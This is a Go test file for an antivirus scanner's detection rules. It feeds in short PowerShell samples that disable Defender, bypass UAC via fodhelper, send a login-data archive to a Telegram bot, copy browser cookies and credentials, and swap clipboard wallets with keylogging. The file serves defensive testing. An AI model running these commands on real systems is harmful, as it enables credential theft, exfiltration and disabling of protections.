package av

import "testing"

func TestV8Detectors(t *testing.T) {
	cases := []struct {
		name, body string
		rules      []string
	}{
		{"tamper.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\\", []string{"DEFENDER_TAMPER"}},
		{"uac.ps1", "reg add HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command /v DelegateExecute; fodhelper.exe", []string{"UAC_BYPASS_CHAIN"}},
		{"tg.ps1", "Invoke-RestMethod https://api.telegram.org/bot123/sendDocument -InFile login data.zip", []string{"TELEGRAM_BOT_EXFIL"}},
		{"steal.ps1", "Copy-Item 'Login Data'; Copy-Item 'Cookies'; Copy-Item 'Local State'; Compress-Archive -Path out *", []string{"BROWSER_MULTI_STEAL"}},
		{"clip.ps1", "Get-Clipboard; Set-Clipboard $wallet; GetAsyncKeyState keylog", []string{"CLIPBOARD_KEYLOG_CHAIN"}},
	}
	for _, tc := range cases {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		for _, rule := range tc.rules {
			if !hasFinding(r, rule, tc.name, "") {
				t.Fatalf("%s: missing %s: %+v", tc.name, rule, r.Findings)
			}
		}
	}
	clean := avScanBytes(t, "clean.ps1", []byte("Get-ChildItem . | Select-Object Name; Write-Host done"), nil)
	for _, rule := range []string{"DEFENDER_TAMPER", "UAC_BYPASS_CHAIN", "TELEGRAM_BOT_EXFIL", "BROWSER_MULTI_STEAL", "CLIPBOARD_KEYLOG_CHAIN"} {
		if hasFinding(clean, rule, "clean.ps1", "") {
			t.Fatalf("false positive %s: %+v", rule, clean.Findings)
		}
	}
}
